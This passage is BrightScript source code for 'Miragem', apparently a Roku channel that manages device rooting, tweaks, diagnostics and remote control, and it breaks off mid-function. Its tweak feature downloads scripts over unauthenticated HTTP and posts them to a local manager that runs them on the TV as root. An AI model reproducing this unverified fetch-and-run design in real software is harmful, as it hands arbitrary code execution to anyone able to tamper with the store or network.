' =====================================================================
' Miragem - canal Roku (SceneGraph)
' Inicio/status, Tweaks (instalar/restaurar via manager), Sistema/
' Diagnostico/Logs, Controle (ECP via /api/remote), Loja e Ajustes.
' =====================================================================

sub init()
    m.defaultManager = "http://127.0.0.1:8090"
    m.defaultStore = "http://192.168.18.150:8800"
    m.defaultLang = "pt"
    m.defaultLaunchId = "dev"
    m.appVersion = "1.1.0"
    m.debugForceInstaller = false
    m.debugSkipGhostlock = false
    m.debugForceKernelUnsupported = false
    m.debugForceDiscovery = false

    m.nav = ["home", "tweaks", "system", "control", "store", "settings"]
    m.navIndex = 0
    m.view = "home"
    m.mode = "manager"
    m.rootPollTicks = 0
    m.zone = "nav"
    m.rows = []
    m.visibleRows = []
    m.sel = 0
    m.scroll = 0
    m.maxRowsHome = 4
    m.maxRows = 7

    m.manager = m.defaultManager
    m.storeUrl = m.defaultStore
    m.lang = m.defaultLang
    m.launchId = m.defaultLaunchId
    loadConfig()

    m.statusData = invalid
    m.statusOnline = false
    m.statusLoaded = false
    m.sysinfo = invalid
    m.sysLoaded = false
    m.diag = invalid
    m.diagLoaded = false
    m.diagError = ""
    m.logs = invalid
    m.logsLoaded = false
    m.logsError = ""
    m.storeData = invalid
    m.storeOnline = false
    m.storeLoaded = false
    m.storeError = ""
    m.storeBase = trimSlash(m.storeUrl)
    m.twRepos = []
    m.twReposLoaded = false
    m.twRepoIndex = invalid
    m.repoBase = ""
    m.twStatusLoaded = false
    m.installed = {}
    m.twEngine = false
    m.twYoutube = 0
    m.twLoading = false
    m.modalOpen = false
    m.kbDialog = invalid
    m.kbTarget = ""
    m.reqSeq = 0
    m.reqQueue = []
    m.reqPending = false
    m.curReq = invalid
    m.pumpTicks = 0
    m.reqStartedAt = 0
    m.toastTicks = 0

    setupStrings()

    m.root = m.top.findNode("root")
    res = m.top.currentDesignResolution
    print "MIRAGEM: design resolution = "; res
    if res <> invalid and res.width > 0 and res.height > 0 then
        sx = res.width / 1920.0
        sy = res.height / 1080.0
        s = sx
        if sy < s then s = sy
        m.root.scale = [s, s]
        m.root.scaleRotateCenter = [0, 0]
        if res.width <= 1280 then
            m.top.findNode("bg").uri = "pkg:/images/bg_hd.png"
        end if
    end if

    vt = m.top.findNode("viewTitle")
    vt.scale = [1.32, 1.32]
    vt.scaleRotateCenter = [0, 0]
    mt = m.top.findNode("modalTitle")
    mt.scale = [1.18, 1.18]
    mt.scaleRotateCenter = [0, 0]

    m.task = m.top.findNode("task")
    m.task.observeField("payload", "onTaskPayload")

    m.clockTimer = CreateObject("roSGNode", "Timer")
    m.clockTimer.duration = 20
    m.clockTimer.repeat = true
    m.clockTimer.observeField("fire", "onClockTick")
    m.clockTimer.control = "start"
    m.top.appendChild(m.clockTimer)

    m.pollTimer = CreateObject("roSGNode", "Timer")
    m.pollTimer.duration = 0.4
    m.pollTimer.repeat = true
    m.pollTimer.observeField("fire", "onPollTick")
    m.pollTimer.control = "start"
    m.top.appendChild(m.pollTimer)

    m.tvIp = getTvIp()
    print "MIRAGEM: init manager="; m.manager; " store="; m.storeUrl; " lang="; m.lang

    m.bsTargets = loadTargetsFile("pkg:/targets.json")
    if targetCount(m.bsTargets) = 0 then m.bsTargets = loadTargetsFile("pkg:/bin/targets.json")
    m.kernelTargets = loadTargetsFile("pkg:/bin/kernels.json")
    if targetCount(m.kernelTargets) = 0 then m.kernelTargets = loadTargetsFile("pkg:/kernels.json")
    m.installer = newInstallerState()
    m.rootCheckPending = false
    m.ecpPending = false
    print "MIRAGEM: bsTargets="; targetCount(m.bsTargets); " ids="; targetIds(m.bsTargets); " kernelTargets="; targetCount(m.kernelTargets); " ids="; targetIds(m.kernelTargets)

    if m.debugForceInstaller then
        m.installer.stage = "menu"
        enterInstallerMode()
    else
        m.installer.stage = "checking"
        enterInstallerMode()
        ' rootcheck e iniciado no primeiro tick do Timer (depois do screen.Show)
    end if
    m.top.setFocus(true)
end sub

' ---------------------------------------------------------------- config

sub loadConfig()
    cfg = {}
    raw = ReadAsciiFile("pkg:/config.json")
    if raw <> invalid and raw <> "" then
        j = parseJson(raw)
        if j <> invalid then cfg = j
    end if
    if getStr(cfg, "manager") <> "" then m.manager = getStr(cfg, "manager")
    if getStr(cfg, "store") <> "" then m.storeUrl = getStr(cfg, "store")
    if getStr(cfg, "lang") <> "" then m.lang = LCase(getStr(cfg, "lang"))
    if getStr(cfg, "launchId") <> "" then m.launchId = getStr(cfg, "launchId")
    if jsonFlag(cfg, "debugForceInstaller") then m.debugForceInstaller = true
    if jsonFlag(cfg, "debugSkipGhostlock") then m.debugSkipGhostlock = true
    if jsonFlag(cfg, "debugForceKernelUnsupported") then m.debugForceKernelUnsupported = true
    if jsonFlag(cfg, "debugForceDiscovery") then m.debugForceDiscovery = true

    sec = CreateObject("roRegistrySection", "Miragem")
    if sec <> invalid then
        v = sec.Read("manager")
        if v <> invalid and v <> "" then m.manager = v
        v = sec.Read("store")
        if v <> invalid and v <> "" then m.storeUrl = v
        v = sec.Read("lang")
        if v <> invalid and v <> "" then m.lang = LCase(v)
        v = sec.Read("launchId")
        if v <> invalid and v <> "" then m.launchId = v
    end if
    m.manager = trimSlash(m.manager)
    m.storeUrl = trimSlash(m.storeUrl)
    if m.lang <> "en" and m.lang <> "pt" then m.lang = "pt"
end sub

sub saveConfig()
    sec = CreateObject("roRegistrySection", "Miragem")
    if sec <> invalid then
        sec.Write("manager", m.manager)
        sec.Write("store", m.storeUrl)
        sec.Write("lang", m.lang)
        sec.Write("launchId", m.launchId)
        sec.Flush()
    end if
end sub

' ---------------------------------------------------------------- strings

sub setupStrings()
    m.str = {
        pt: {
            nav_home: "Início", nav_tweaks: "Tweaks", nav_system: "Sistema",
            nav_control: "Controle", nav_store: "Loja", nav_settings: "Ajustes",
            eyebrow: "MIRAGEM · CANAL ROKU",
            home_title: "Sua TV, outras possibilidades.",
            home_sub: "Root, tweaks, diagnóstico e controle em um só app.",
            tweaks_title: "Tweaks",
            tweaks_sub: "Loja local de tweaks: instale ou restaure pelo gerenciador da TV.",
            system_title: "Sistema",
            system_sub: "Informações da TV, diagnóstico e logs do gerenciador.",
            logs_title: "Logs",
            logs_sub: "Últimas linhas dos logs disponíveis no gerenciador.",
            control_title: "Controle",
            control_sub: "Envie teclas ECP e comandos pela API do gerenciador.",
            store_title: "Loja",
            store_sub: "Catálogo do repositório de tweaks configurado.",
            settings_title: "Ajustes",
            settings_sub: "Endereços do manager e da loja, idioma e app padrão.",
            on: "Ativo", off: "Desligado", offline: "Offline", online: "Online",
            loading: "Carregando…",
            tile_root: "ROOT", tile_superroot: "SUPERROOT", tile_shell: "SHELL 2222 · DEV", tile_store: "LOJA",
            refresh: "Atualizar", open: "Abrir", install: "Instalar", restore: "Restaurar",
            view: "Ver", send: "Enviar", edit: "Editar", test: "Testar", reset: "Restaurar",
            retry: "Tentar",
            home_refresh: "Atualizar status",
            home_tweaks: "Tweaks", home_system: "Sistema e diagnóstico",
            home_control: "Controle remoto", home_store: "Loja de tweaks",
            manager_online: "Manager online",
            manager_offline: "Manager offline",
            manager_offline_sub: "Sem resposta do manager. A loja ainda pode ser usada; instalar tweaks exige o manager.",
            logging: "Carregando…",
            tw_refresh: "Atualizar lista e status",
            store_refresh: "Atualizar loja",
            tw_offline: "Manager offline: veja a loja, mas instalar/restaurar exige o manager.",
            tw_store_fail: "Loja offline ou inacessível",
            tw_status: "Status de instalação indisponível",
            sys_refresh: "Atualizar sistema e diagnóstico",
            sys_logs: "Abrir logs (miragemd · home-lite · dmesg)",
            sys_summary: "Resumo do diagnóstico",
            sys_info_sys: "Sistema",
            sys_info_mem: "Memória e disco",
            sys_info_root: "Root e Superroot",
            sys_info_net: "Rede, DNS e tweaks",
            logs_refresh: "Atualizar logs",
            log_view: "Ver",
            ctrl_home: "Home", ctrl_back: "Voltar", ctrl_up: "Cima", ctrl_down: "Baixo",
            ctrl_left: "Esquerda", ctrl_right: "Direita", ctrl_ok: "OK",
            ctrl_play: "Play/Pause", ctrl_power: "Power", ctrl_volup: "Volume +",
            ctrl_voldown: "Volume −", ctrl_mute: "Mudo", ctrl_info: "Info",
            ctrl_replay: "Replay", ctrl_fwd: "Avançar", ctrl_rev: "Retroceder",
            ctrl_reload: "Recarregar Home",
            ctrl_query: "Consultar app ativo (active-app)",
            ctrl_launch: "Abrir app por ID",
            ctrl_setid: "Definir ID do app…",
            set_manager: "Manager (TV)", set_store: "Loja de tweaks",
            set_lang: "Idioma / Language", set_launchid: "ID do app para abrir",
            set_test: "Testar conexões", set_reset: "Restaurar endereços padrão",
            set_info: "Configuração",
            kb_hint: "Digite o valor e escolha OK", kb_ok: "OK", kb_cancel: "Cancelar",
            modal_hint: "OK ou Back para fechar",
            run_ok: "Tweak concluído", run_fail: "Falha no tweak",
            ctrl_fail: "Falha no controle", ctrl_query_title: "App ativo",
            toast_sent: "Comando enviado", toast_launch: "Abrindo app ",
            toast_refresh: "Atualizando…", toast_saved: "Configuração salva",
            toast_tw_start: "Baixando script…", toast_tw_run: "Executando ",
            toast_offline: "Manager offline", toast_reset: "Endereços padrão restaurados",
            toast_test: "Testando conexões…",
            hint_nav: "↑↓ menu · → ou OK entrar · Replay atualizar · Back voltar/sair",
            hint_content: "↑↓ rolar · OK selecionar · ← menu · Back voltar · Replay atualizar",
            hint_modal: "OK ou Back para fechar",
            nav_foot: "miragem 1.0.0" + Chr(10) + "SceneGraph · Roku OS" + Chr(10) + "manager:" + Chr(10),
            no_internet: "sem conexão",
            experimental: "EXPERIMENTAL"
        },
        en: {
            nav_home: "Home", nav_tweaks: "Tweaks", nav_system: "System",
            nav_control: "Control", nav_store: "Store", nav_settings: "Settings",
            eyebrow: "MIRAGEM · ROKU CHANNEL",
            home_title: "Your TV, other possibilities.",
            home_sub: "Root, tweaks, diagnostics and remote control in one app.",
            tweaks_title: "Tweaks",
            tweaks_sub: "Local tweak store: install or restore through the TV manager.",
            system_title: "System",
            system_sub: "TV information, diagnostics and manager logs.",
            logs_title: "Logs",
            logs_sub: "Latest lines from logs available on the manager.",
            control_title: "Control",
            control_sub: "Send ECP keys and commands through the manager API.",
            store_title: "Store",
            store_sub: "Catalog from the configured tweak repository.",
            settings_title: "Settings",
            settings_sub: "Manager and store addresses, language and default app.",
            on: "Active", off: "Off", offline: "Offline", online: "Online",
            loading: "Loading…",
            tile_root: "ROOT", tile_superroot: "SUPERROOT", tile_shell: "SHELL 2222 · DEV", tile_store: "STORE",
            refresh: "Refresh", open: "Open", install: "Install", restore: "Restore",
            view: "View", send: "Send", edit: "Edit", test: "Test", reset: "Reset",
            retry: "Retry",
            home_refresh: "Refresh status",
            home_tweaks: "Tweaks", home_system: "System & diagnostics",
            home_control: "Remote control", home_store: "Tweak store",
            manager_online: "Manager online",
            manager_offline: "Manager offline",
            manager_offline_sub: "No response from manager. The store can still be browsed; installing tweaks requires the manager.",
            logging: "Loading…",
            tw_refresh: "Refresh list and status",
            store_refresh: "Refresh store",
            tw_offline: "Manager offline: you can browse the store, but install/restore requires the manager.",
            tw_store_fail: "Store offline or unreachable",
            tw_status: "Install status unavailable",
            sys_refresh: "Refresh system and diagnostics",
            sys_logs: "Open logs (miragemd · home-lite · dmesg)",
            sys_summary: "Diagnostics summary",
            sys_info_sys: "System",
            sys_info_mem: "Memory and disk",
            sys_info_root: "Root and Superroot",
            sys_info_net: "Network, DNS and tweaks",
            logs_refresh: "Refresh logs",
            log_view: "View",
            ctrl_home: "Home", ctrl_back: "Back", ctrl_up: "Up", ctrl_down: "Down",
            ctrl_left: "Left", ctrl_right: "Right", ctrl_ok: "OK",
            ctrl_play: "Play/Pause", ctrl_power: "Power", ctrl_volup: "Volume +",
            ctrl_voldown: "Volume −", ctrl_mute: "Mute", ctrl_info: "Info",
            ctrl_replay: "Replay", ctrl_fwd: "Fast Forward", ctrl_rev: "Rewind",
            ctrl_reload: "Reload Home",
            ctrl_query: "Query active app (active-app)",
            ctrl_launch: "Launch app by ID",
            ctrl_setid: "Set app ID…",
            set_manager: "Manager (TV)", set_store: "Tweak store",
            set_lang: "Idioma / Language", set_launchid: "App ID to launch",
            set_test: "Test connections", set_reset: "Restore default addresses",
            set_info: "Configuration",
            kb_hint: "Type the value and choose OK", kb_ok: "OK", kb_cancel: "Cancel",
            modal_hint: "OK or Back to close",
            run_ok: "Tweak finished", run_fail: "Tweak failed",
            ctrl_fail: "Remote failed", ctrl_query_title: "Active app",
            toast_sent: "Command sent", toast_launch: "Launching app ",
            toast_refresh: "Refreshing…", toast_saved: "Settings saved",
            toast_tw_start: "Downloading script…", toast_tw_run: "Running ",
            toast_offline: "Manager offline", toast_reset: "Default addresses restored",
            toast_test: "Testing connections…",
            hint_nav: "↑↓ menu · → or OK enter · Replay refresh · Back back/exit",
            hint_content: "↑↓ scroll · OK select · ← menu · Back back · Replay refresh",
            hint_modal: "OK or Back to close",
            nav_foot: "miragem 1.0.0" + Chr(10) + "SceneGraph · Roku OS" + Chr(10) + "manager:" + Chr(10),
            no_internet: "no connection",
            experimental: "EXPERIMENTAL"
        }
    }
end sub

function T(k as String) as String
    d = m.str[m.lang]
    if d <> invalid and d.DoesExist(k) then return d[k]
    d = m.str["pt"]
    if d <> invalid and d.DoesExist(k) then return d[k]
    return k
end function

function tr(k as String) as String
    return T(k)
end function

sub toggleLang()
    if m.lang = "pt" then
        m.lang = "en"
    else
        m.lang = "pt"
    end if
    saveConfig()
    showToast(T("toast_saved"))
end sub

' ---------------------------------------------------------------- helpers

function parseJson(txt as String) as Object
    if txt = invalid or txt = "" then return invalid
    return ParseJSON(txt)
end function

function getStr(o as Object, k as String) as String
    if o = invalid then return ""
    if type(o) <> "roAssociativeArray" then return ""
    if not o.DoesExist(k) then return ""
    v = o[k]
    if v = invalid then return ""
    return v
end function

function getInt(o as Object, k as String) as Integer
    if o = invalid or type(o) <> "roAssociativeArray" then return 0
    if not o.DoesExist(k) then return 0
    v = o[k]
    if v = invalid then return 0
    return Int(v)
end function

function truthy(v as Dynamic) as Boolean
    if v = true or v = 1 then return true
    if type(v) = "String" then
        s = LCase(v)
        if s = "true" or s = "1" then return true
    end if
    return false
end function

function jsonFlag(o as Object, k as String) as Boolean
    if o = invalid or type(o) <> "roAssociativeArray" then return false
    if not o.DoesExist(k) then return false
    return truthy(o[k])
end function

function trimSlash(u as String) as String
    s = u
    while Len(s) > 0 and Mid(s, Len(s), 1) = "/"
        s = Left(s, Len(s) - 1)
    end while
    return s
end function

function TrimStr(s as String) as String
    r = s
    while Len(r) > 0 and (Left(r, 1) = " " or Left(r, 1) = Chr(9) or Left(r, 1) = Chr(10) or Left(r, 1) = Chr(13))
        r = Mid(r, 2)
    end while
    while Len(r) > 0 and (Right(r, 1) = " " or Right(r, 1) = Chr(9) or Right(r, 1) = Chr(10) or Right(r, 1) = Chr(13))
        r = Left(r, Len(r) - 1)
    end while
    return r
end function

function hostOf(u as String) as String
    s = u
    p = Instr(1, s, "://")
    if p > 0 then s = Mid(s, p + 3)
    p = Instr(1, s, "/")
    if p > 0 then s = Left(s, p - 1)
    return s
end function

function dirOf(u as String) as String
    s = trimSlash(u)
    lastSlash = 0
    startIdx = 1
    while true
        p = Instr(startIdx, s, "/")
        if p = 0 then exit while
        lastSlash = p
        startIdx = p + 1
    end while
    if lastSlash <= 8 then return s
    return Mid(s, 1, lastSlash - 1)
end function

function clip(s as String, n as Integer) as String
    if s = invalid then return ""
    if Len(s) <= n then return s
    return Left(s, n) + "…"
end function

function tailText(s as String, n as Integer) as String
    if s = invalid then return ""
    if Len(s) <= n then return s
    return "…" + Right(s, n)
end function

function fmtUptime(sec as Integer) as String
    s = Int(sec)
    if s <= 0 then return "—"
    d = Int(s / 86400)
    h = Int((s mod 86400) / 3600)
    mi = Int((s mod 3600) / 60)
    out = ""
    if d > 0 then out = out + Str(d).Trim() + "d "
    if h > 0 or d > 0 then out = out + Str(h).Trim() + "h "
    out = out + Str(mi).Trim() + "min"
    return out
end function

function fmtMB(kb as Integer) as String
    mb = Int(kb / 1024)
    return Str(mb).Trim() + " MB"
end function

function b64Encode(s as String) as String
    ba = CreateObject("roByteArray")
    ba.FromAsciiString(s)
    return ba.ToBase64String()
end function

function urlEncode(s as String) as String
    out = ""
    ba = CreateObject("roByteArray")
    ba.FromAsciiString(s)
    for i = 0 to ba.Count() - 1
        b = ba[i]
        if b < 0 then b = b + 256
        ok = false
        if b >= 48 and b <= 57 then ok = true
        if b >= 65 and b <= 90 then ok = true
        if b >= 97 and b <= 122 then ok = true
        if b = 45 or b = 46 or b = 95 or b = 126 then ok = true
        if ok then
            out = out + Chr(b)
        else
            h = UCase(StrI(b, 16))
            if Len(h) < 2 then h = "0" + h
            out = out + "%" + h
        end if
    end for
    return out
end function

function getTvIp() as String
    ip = ""
    di = CreateObject("roDeviceInfo")
    if di <> invalid then
        addrs = di.GetIPAddrs()
        if addrs <> invalid then
            for each k in addrs
                v = addrs[k]
                if ip = "" and v <> invalid and v <> "127.0.0.1" and Instr(1, v, ":") = 0 then
                    ip = v
                end if
            end for
        end if
    end if
    if ip = "" then ip = hostOf(m.manager)
    return ip
end function

' ---------------------------------------------------------------- http queue

function addCacheBust(url as String) as String
    ts = Str(CreateObject("roDateTime").AsSeconds()).Trim()
    if Instr(1, url, "?") > 0 then return url + "&_=" + ts
    return url + "?_=" + ts
end function

function isManagerTag(tag as String) as Boolean
    if tag = "status" or tag = "sysinfo" or tag = "diag" or tag = "logs" then return true
    if tag = "twstatus" or tag = "twrepos" or tag = "tweakrun" or tag = "remote" then return true
    return false
end function

sub queueReq(url as String, method as String, body as String, tag as String, extra)
    if url = invalid or url = "" then return
    if UCase(method) = "GET" then url = addCacheBust(url)
    m.reqSeq = m.reqSeq + 1
    req = {
        id: Str(m.reqSeq).Trim(),
        url: url,
        method: UCase(method),
        body: body,
        tag: tag,
        extra: extra
    }
    m.reqQueue.Push(req)
    pumpQueue()
end sub

sub pumpQueue()
    if m.reqPending then return
    if m.pumpTicks > 0 then return
    if m.reqQueue.Count() = 0 then return
    req = m.reqQueue.Shift()
    m.reqPending = true
    m.curReq = req
    m.task.reqId = req.id
    m.task.url = req.url
    m.task.method = req.method
    m.task.body = req.body
    m.reqStartedAt = CreateObject("roDateTime").AsSeconds()
    m.task.control = "RUN"
end sub

sub onTaskPayload()
    handleTaskResult()
end sub

sub handleTaskResult()
    if not m.reqPending then return
    req = m.curReq
    if req = invalid then return
    res = m.task.payload
    if res = invalid then return
    if res.reqId <> req.id then return
    m.reqPending = false
    m.curReq = invalid
    m.pumpTicks = 3
    processResponse(req, res)
end sub

sub onClockTick()
    updateHeader()
end sub

sub onPollTick()
    if m.toastTicks > 0 then
        m.toastTicks = m.toastTicks - 1
        if m.toastTicks = 0 then hideToast()
    end if
    if m.mode = "installer" then
        if m.installer.stage = "running" and m.installer.phase = "wait_root" then
            installerWaitTick()
        else if m.installer.stage = "checking" then
            if not m.ecpPending then queueRootCheck()
        else if m.installer.stage <> "running" then
            m.rootPollTicks = m.rootPollTicks + 1
            if m.rootPollTicks >= 6 then
                m.rootPollTicks = 0
                queueRootCheck()
            end if
        end if
    end if
    if m.reqPending then
        sec = CreateObject("roDateTime").AsSeconds()
        if sec - m.reqStartedAt > 14 then
            req = m.curReq
            if req <> invalid then
                m.reqPending = false
                m.curReq = invalid
                m.pumpTicks = 3
                res = { reqId: req.id, ok: false, status: 0, body: "", error: "timeout (app)", url: req.url }
                processResponse(req, res)
            end if
        end if
    else
        handleTaskResult()
    end if
    if m.pumpTicks > 0 then
        m.pumpTicks = m.pumpTicks - 1
        if m.pumpTicks = 0 then pumpQueue()
    end if
end sub

sub processResponse(req as Object, res as Object)
    tag = req.tag
    if tag = "rootcheck" then
        m.rootCheckPending = false
        rootOk = false
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid and jsonFlag(j, "root") then rootOk = true
        end if
        if rootOk or m.installer.stage = "checking" then print "MIRAGEM: rootcheck ok="; rootOk; " stage="; m.installer.stage
        if rootOk and not m.debugForceInstaller then
            enterManagerMode()
        else
            if m.installer.stage = "checking" and not m.ecpPending then
                ' fonte redundante de alvo: ECP local (pode falhar/403 em loopback; nao bloqueia)
                m.ecpPending = true
                queueReq("http://127.0.0.1:8060/query/device-info", "GET", "", "ecpdevinfo", invalid)
            else if m.installer.stage = "checking" then
                m.installer.stage = "menu"
                renderInstallerView()
                updateFocusVisual()
            end if
        end if
        return
    end if
    if tag = "ecpdevinfo" then
        m.ecpPending = false
        if res.ok and res.body <> "" then
            body = res.body
            e = {}
            e["software-version"] = xmlValue(body, "software-version")
            e["software-build"] = xmlValue(body, "software-build")
            e["build-number"] = xmlValue(body, "build-number")
            e["model-number"] = xmlValue(body, "model-number")
            e["model-name"] = xmlValue(body, "model-name")
            e["friendly-device-name"] = xmlValue(body, "friendly-device-name")
            m.installer.ecpInfo = e
            print "MIRAGEM: ECP raw sw-version='"; e["software-version"]; "' sw-build='"; e["software-build"]
            print "MIRAGEM: ECP raw build-number='"; e["build-number"]; "' model-number='"; e["model-number"]; "' model-name='"; e["model-name"]
        else
            print "MIRAGEM: ECP device-info indisponivel status="; res.status; " err="; res.error
        end if
        if m.installer.stage = "checking" then
            m.installer.stage = "menu"
            renderInstallerView()
            updateFocusVisual()
        end if
        return
    end if
    if isManagerTag(tag) then
        if res.status > 0 then
            m.statusOnline = true
        else
            m.statusOnline = false
        end if
    end if

    if tag = "status" then
        m.statusLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                m.statusData = j
                m.statusOnline = true
            end if
        else
            m.statusData = invalid
            if res.status <= 0 then m.statusOnline = false
        end if
        print "MIRAGEM: manager status ok="; res.ok; " online="; m.statusOnline; " root="; jsonFlag(m.statusData, "root")

    else if tag = "sysinfo" then
        m.sysLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then m.sysinfo = j
        end if

    else if tag = "diag" then
        m.diagLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                m.diag = j
                m.diagError = ""
            else
                m.diagError = "JSON invalido"
            end if
        else
            m.diag = invalid
            m.diagError = res.error
        end if

    else if tag = "logs" then
        m.logsLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                m.logs = j
                m.logsError = ""
            else
                m.logsError = "JSON invalido"
            end if
        else
            m.logs = invalid
            m.logsError = res.error
        end if

    else if tag = "twstatus" then
        m.twStatusLoaded = true
        m.installed = {}
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid and j.installed <> invalid then
                for each it in j.installed
                    tid = getStr(it, "id")
                    if tid <> "" then m.installed[tid] = true
                end for
            end if
            if j <> invalid then
                m.twEngine = jsonFlag(j, "engine")
                m.twYoutube = getInt(j, "youtube")
            end if
        end if

    else if tag = "twrepos" then
        m.twReposLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid and j.repos <> invalid then m.twRepos = j.repos
        end if
        if m.storeLoaded and not m.storeOnline then queueFallbackRepo()

    else if tag = "store" then
        m.storeLoaded = true
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                m.storeData = j
                m.storeOnline = true
                m.storeError = ""
                m.storeBase = trimSlash(m.storeUrl)
            else
                m.storeData = invalid
                m.storeOnline = false
                m.storeError = "JSON invalido"
            end if
        else
            m.storeData = invalid
            m.storeOnline = false
            m.storeError = res.error
            queueFallbackRepo()
        end if

    else if tag = "repoindex" then
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                m.twRepoIndex = j
                if req.extra <> invalid then m.repoBase = getStr(req.extra, "base")
            end if
        end if

    else if tag = "tweakscript" then
        if res.ok then
            ex = req.extra
            if ex <> invalid then
                b64 = b64Encode(res.body)
                form = "id=" + urlEncode(getStr(ex, "id")) + "&kind=" + urlEncode(getStr(ex, "kind")) + "&script=" + urlEncode(b64)
                showToast(T("toast_tw_run") + getStr(ex, "name") + "…")
                queueReq(m.manager + "/api/tweaks/run", "POST", form, "tweakrun", {
                    id: getStr(ex, "id"),
                    kind: getStr(ex, "kind"),
                    name: getStr(ex, "name")
                })
            end if
        else
            body = T("run_fail") + Chr(10) + req.url + Chr(10) + res.error
            if res.body <> "" then body = body + Chr(10) + clip(res.body, 800)
            showModal(T("run_fail"), body, T("modal_hint"))
        end if

    else if tag = "tweakrun" then
        ok = false
        out = ""
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid then
                ok = jsonFlag(j, "ok")
                out = getStr(j, "output")
                if out = "" then out = getStr(j, "msg")
            end if
        else
            out = res.error
            if res.body <> "" then out = out + Chr(10) + clip(res.body, 1200)
        end if
        if ok then
            if out = "" then out = "(sem saída)"
            showModal(T("run_ok"), tailText(out, 3600), T("modal_hint"))
        else
            if out = "" then out = "(sem detalhes)"
            showModal(T("run_fail"), tailText(out, 3600), T("modal_hint"))
        end if
        m.twStatusLoaded = false
        queueReq(m.manager + "/api/tweaks/status", "GET", "", "twstatus", invalid)
        m.sysLoaded = false
        queueReq(m.manager + "/api/sysinfo", "GET", "", "sysinfo", invalid)

    else if tag = "remote" then
        act = ""
        if req.extra <> invalid then act = getStr(req.extra, "action")
        if res.ok then
            j = parseJson(res.body)
            if j <> invalid and jsonFlag(j, "ok") then
                out = getStr(j, "output")
                if act = "query" then
                    if out = "" then out = "(vazio)"
                    showModal(T("ctrl_query_title"), tailText(out, 3000), T("modal_hint"))
                else if act = "launch" then
                    id = getStr(req.extra, "id")
                    showToast(T("toast_launch") + id + "…")
                else
                    showToast(T("toast_sent"))
                end if
            else
                msg = ""
                if j <> invalid then
                    msg = getStr(j, "output")
                    if msg = "" then msg = getStr(j, "msg")
                end if
                if msg = "" then msg = res.error
                if msg = "" then msg = res.body
                showModal(T("ctrl_fail"), clip(msg, 2000), T("modal_hint"))
            end if
        else
            msg = res.error
            if res.body <> "" then msg = msg + Chr(10) + clip(res.body, 1200)
            showModal(T("ctrl_fail"), msg, T("modal_hint"))
        end if
    end if

    refreshView()
end sub

' ---------------------------------------------------------------- loaders

sub queueFallbackRepo()
    if m.storeOnline then return
    if m.twRepoIndex <> invalid then return
    if m.twFallbackTried then return
    if m.twRepos = invalid then return
    m.twFallbackTried = true
    storeIdx = trimSlash(m.storeUrl) + "/index.json"
    for each r in m.twRepos
        if m.twRepoIndex = invalid and jsonFlag(r, "enabled") then
            u = getStr(r, "url")
            if u <> "" and u <> storeIdx then
                print "MIRAGEM: loja direta falhou; tentando repo "; u
                queueReq(u, "GET", "", "repoindex", { base: dirOf(u) })
            end if
        end if
    end for
end sub

sub loadHome(force as Boolean)
    if force or not m.statusLoaded then
        m.statusLoaded = true
        queueReq(m.manager + "/api/status", "GET", "", "status", invalid)
    end if
    if force or not m.sysLoaded then
        m.sysLoaded = true
        queueReq(m.manager + "/api/sysinfo", "GET", "", "sysinfo", invalid)
    end if
    if force or not m.storeLoaded then
        m.storeLoaded = true
        m.twFallbackTried = false
        queueReq(m.storeUrl + "/index.json", "GET", "", "store", invalid)
    end if
    if force then showToast(T("toast_refresh"))
end sub

sub loadTweaks(force as Boolean)
    if force then
        m.twStatusLoaded = false
        m.twReposLoaded = false
        m.storeLoaded = false
        m.twFallbackTried = false
        m.twRepoIndex = invalid
        showToast(T("toast_refresh"))
    end if
    if not m.twStatusLoaded then
        m.twStatusLoaded = true
        queueReq(m.manager + "/api/tweaks/status", "GET", "", "twstatus", invalid)
    end if
    if not m.twReposLoaded then
        m.twReposLoaded = true
        queueReq(m.manager + "/api/tweaks/repos", "GET", "", "twrepos", invalid)
    end if
    if not m.storeLoaded then
        m.storeLoaded = true
        queueReq(m.storeUrl + "/index.json", "GET", "", "store", invalid)
    end if
end sub

sub loadStore(force as Boolean)
    if force then
        m.storeLoaded = false
        m.twFallbackTried = false
        showToast(T("toast_refresh"))
    end if
    if not m.storeLoaded then
        m.storeLoaded = true
        queueReq(m.storeUrl + "/index.json", "GET", "", "store", invalid)
    end if
end sub

sub loadSystem(force as Boolean)
    if force then
        m.sysLoaded = false
        m.diagLoaded = false
        showToast(T("toast_refresh"))
    end if
    if not m.sysLoaded then
        m.sysLoaded = true
        queueReq(m.manager + "/api/sysinfo", "GET", "", "sysinfo", invalid)
    end if
    if not m.diagLoaded then
        m.diagLoaded = true
        queueReq(m.manager + "/api/diag", "GET", "", "diag", invalid)
    end if
end sub

sub loadLogs(force as Boolean)
    if force then
        m.logsLoaded = false
        showToast(T("toast_refresh"))
    end if
    if not m.logsLoaded then
        m.logsLoaded = true
        queueReq(m.manager + "/api/logs", "GET", "", "logs", invalid)
    end if
end sub

sub sendRemote(action as String, key as String, appId as String, path as String)
    form = "action=" + urlEncode(action)
    if key <> "" then form = form + "&key=" + urlEncode(key)
    if appId <> "" then form = form + "&id=" + urlEncode(appId)
    if path <> "" then form = form + "&path=" + urlEncode(path)
    queueReq(m.manager + "/api/remote", "POST", form, "remote", {
        action: action, key: key, id: appId, path: path
    })
end sub

sub runTweak(tw as Object, kind as String, base as String)
    if tw = invalid then return
    demoT = T("run_fail")
    if not m.statusOnline then
        showModal(demoT, T("tw_offline") + Chr(10) + m.manager, T("modal_hint"))
        return
    end if
    rel = ""
    if kind = "install" then rel = getStr(tw, "install")
    if kind = "restore" then rel = getStr(tw, "restore")
    tid = getStr(tw, "id")
    name = getStr(tw, "name")
    if name = "" then name = tid
    if rel = "" or tid = "" then
        showModal(demoT, "tweak sem script " + kind + ": " + tid, T("modal_hint"))
        return
    end if
    url = trimSlash(base) + "/" + rel
    print "MIRAGEM: tweak "; tid; " "; kind; " script="; url
    showToast(T("toast_tw_start") + " " + name)
    queueReq(url, "GET", "", "tweakscript", {
        tw: tw, kind: kind, base: base, id: tid, name: name
    })
end sub

' ---------------------------------------------------------------- chrome

function pad2(n as Integer) as String
